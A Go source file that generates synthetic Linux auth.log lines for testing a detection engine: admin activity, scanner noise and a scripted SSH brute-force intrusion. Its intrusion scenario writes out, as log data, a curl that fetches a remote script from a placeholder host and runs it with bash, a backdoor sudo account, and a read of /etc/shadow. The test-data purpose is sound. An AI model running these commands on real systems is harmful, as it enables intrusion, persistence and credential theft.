// Package loggen produces realistic Linux auth.log lines for demos and
// tests: normal admin activity, background internet noise, and a scripted
// intrusion (SSH brute force, a successful login, privilege escalation and
// persistence).
//
// All addresses come from the documentation ranges (RFC 5737), so the data
// never points at real hosts.
package loggen

import (
	"fmt"
	"math/rand/v2"
	"time"
)

// Line is one log line and when it should be written.
type Line struct {
	Time time.Time
	Text string
}

// Host and addresses used by the scenarios.
const (
	Hostname   = "web-prod-01"
	AdminIP    = "192.0.2.10"     // the legitimate admin
	AttackerIP = "203.0.113.66"   // the intruder
	ScannerIP  = "198.51.100.200" // unrelated internet noise
	PayloadURL = "http://198.51.100.23/x.sh"
)

// Generator builds scenarios. Rand makes output reproducible in tests.
type Generator struct {
	Rand *rand.Rand
	pid  int
}

// New returns a Generator seeded with seed.
func New(seed uint64) *Generator {
	return &Generator{Rand: rand.New(rand.NewPCG(seed, seed^0x9e3779b97f4a7c15)), pid: 1000} // #nosec G404 -- demo data
}

func (g *Generator) nextPID() int {
	g.pid += 1 + g.Rand.IntN(40)
	return g.pid
}

func line(t time.Time, prog string, pid int, msg string) Line {
	// RFC 3339 timestamps, as written by rsyslog on current Ubuntu and Debian.
	return Line{Time: t, Text: fmt.Sprintf("%s %s %s[%d]: %s", t.UTC().Format("2006-01-02T15:04:05.000000-07:00"), Hostname, prog, pid, msg)}
}

func sudo(t time.Time, pid int, user, cwd, cmd string) Line {
	return line(t, "sudo", pid, fmt.Sprintf("%8s : TTY=pts/1 ; PWD=%s ; USER=root ; COMMAND=%s", user, cwd, cmd))
}

// AdminSession is a normal day: the admin logs in with a key and patches the box.
func (g *Generator) AdminSession(start time.Time) []Line {
	sshd, t := g.nextPID(), start
	out := []Line{
		line(t, "sshd", sshd, fmt.Sprintf("Accepted publickey for tyler from %s port %d ssh2: ED25519 SHA256:q1x9mZ2b8YtV4", AdminIP, 50000+g.Rand.IntN(10000))),
		line(t.Add(100*time.Millisecond), "sshd", sshd, "pam_unix(sshd:session): session opened for user tyler(uid=1000) by (uid=0)"),
		sudo(t.Add(20*time.Second), g.nextPID(), "tyler", "/home/tyler", "/usr/bin/apt update"),
		sudo(t.Add(50*time.Second), g.nextPID(), "tyler", "/home/tyler", "/usr/bin/apt upgrade -y"),
		sudo(t.Add(3*time.Minute), g.nextPID(), "tyler", "/home/tyler", "/usr/bin/systemctl restart nginx"),
		line(t.Add(4*time.Minute), "sshd", sshd, "pam_unix(sshd:session): session closed for user tyler"),
	}
	return out
}

// Noise is a handful of failed logins from an internet scanner.
func (g *Generator) Noise(start time.Time, n int) []Line {
	users := []string{"ubuntu", "test", "oracle", "pi", "git"}
	var out []Line
	t := start
	for i := 0; i < n; i++ {
		u := users[g.Rand.IntN(len(users))]
		out = append(out, line(t, "sshd", g.nextPID(), fmt.Sprintf("Invalid user %s from %s port %d", u, ScannerIP, 30000+g.Rand.IntN(30000))))
		t = t.Add(time.Duration(20+g.Rand.IntN(60)) * time.Second)
	}
	return out
}

// Intrusion is the attack story the detection engine should eventually catch:
//  1. a fast SSH password guessing run against common accounts
//  2. a successful password login as "deploy" from the same address
//  3. sudo to download and run a script
//  4. a backdoor account, and an attempt by it to use sudo
func (g *Generator) Intrusion(start time.Time) []Line {
	var out []Line
	t := start
	users := []string{"root", "admin", "deploy", "ubuntu", "root", "postgres", "deploy", "admin"}
	for i := 0; i < 40; i++ {
		u := users[i%len(users)]
		msg := fmt.Sprintf("Failed password for %s from %s port %d ssh2", u, AttackerIP, 40000+g.Rand.IntN(20000))
		if u == "admin" || u == "ubuntu" || u == "postgres" {
			msg = fmt.Sprintf("Failed password for invalid user %s from %s port %d ssh2", u, AttackerIP, 40000+g.Rand.IntN(20000))
		}
		out = append(out, line(t, "sshd", g.nextPID(), msg))
		t = t.Add(time.Duration(300+g.Rand.IntN(900)) * time.Millisecond)
	}

	t = t.Add(4 * time.Second)
	sshd := g.nextPID()
	out = append(out,
		line(t, "sshd", sshd, fmt.Sprintf("Accepted password for deploy from %s port %d ssh2", AttackerIP, 40000+g.Rand.IntN(20000))),
		line(t.Add(150*time.Millisecond), "sshd", sshd, "pam_unix(sshd:session): session opened for user deploy(uid=1002) by (uid=0)"),
	)

	t = t.Add(45 * time.Second)
	out = append(out,
		sudo(t, g.nextPID(), "deploy", "/home/deploy", "/usr/bin/id"),
		sudo(t.Add(20*time.Second), g.nextPID(), "deploy", "/tmp", "/usr/bin/curl -fsSL "+PayloadURL+" -o /tmp/.x.sh"),
		sudo(t.Add(30*time.Second), g.nextPID(), "deploy", "/tmp", "/bin/bash /tmp/.x.sh"),
		line(t.Add(32*time.Second), "useradd", g.nextPID(), "new user: name=sysupdate, UID=1003, GID=1003, home=/home/sysupdate, shell=/bin/bash, from=/dev/pts/1"),
		sudo(t.Add(40*time.Second), g.nextPID(), "deploy", "/tmp", "/usr/sbin/usermod -aG sudo sysupdate"),
		sudo(t.Add(55*time.Second), g.nextPID(), "deploy", "/tmp", "/usr/bin/cat /etc/shadow"),
		line(t.Add(2*time.Minute), "sshd", sshd, "pam_unix(sshd:session): session closed for user deploy"),
	)
	return out
}

// Story returns a full demo timeline ending at end: admin work, scanner
// noise, then the intrusion.
func (g *Generator) Story(end time.Time) []Line {
	start := end.Add(-30 * time.Minute)
	var out []Line
	out = append(out, g.AdminSession(start)...)
	out = append(out, g.Noise(start.Add(8*time.Minute), 6)...)
	out = append(out, g.Intrusion(start.Add(20*time.Minute))...)
	return out
}
